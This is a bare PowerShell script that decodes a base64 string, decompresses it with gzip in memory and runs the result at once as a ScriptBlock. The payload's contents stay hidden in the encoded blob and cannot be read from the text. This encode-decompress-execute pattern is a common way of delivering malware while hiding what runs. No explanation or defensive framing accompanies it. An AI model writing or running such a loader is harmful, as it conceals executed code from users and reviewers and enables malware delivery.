$z='H4sIAAAAAAAACl2OvWrDMBSFdz3FHUxkD06TteDBTRXaUoioA+0WFOU6EQjJXF2VhOB3L9hd2vHwnb9CEUVqLbsYNGGPhMEiNCA7joMUhaZ4JkzpH3QeA/vbJgZ2IaMUTDe4CwCA4uzj0fjH97bbq6/X/Wb3rKCB1QQXUL5FF2pt+ALlB6bov3FWMsVMFmW1nOUxO396wCtjSC6GmtCjSbgc0lpWU5nroSz+zNQBYVXBHfDqGNYwihGsYXv5/fZJjrHeZR4yg1T66dC1W3XQL22nmt44jyc5Gee8GMUPlP193CEBAAA='
$y=[Convert]::FromBase64String($z)
$w=New-Object IO.MemoryStream(,$y)
$v=New-Object IO.Compression.GzipStream($w,[IO.Compression.CompressionMode]::Decompress)
$u=New-Object IO.MemoryStream
$v.CopyTo($u);$v.Dispose()
$t=[Text.Encoding]::UTF8.GetString($u.ToArray())
& ([ScriptBlock]::Create($t))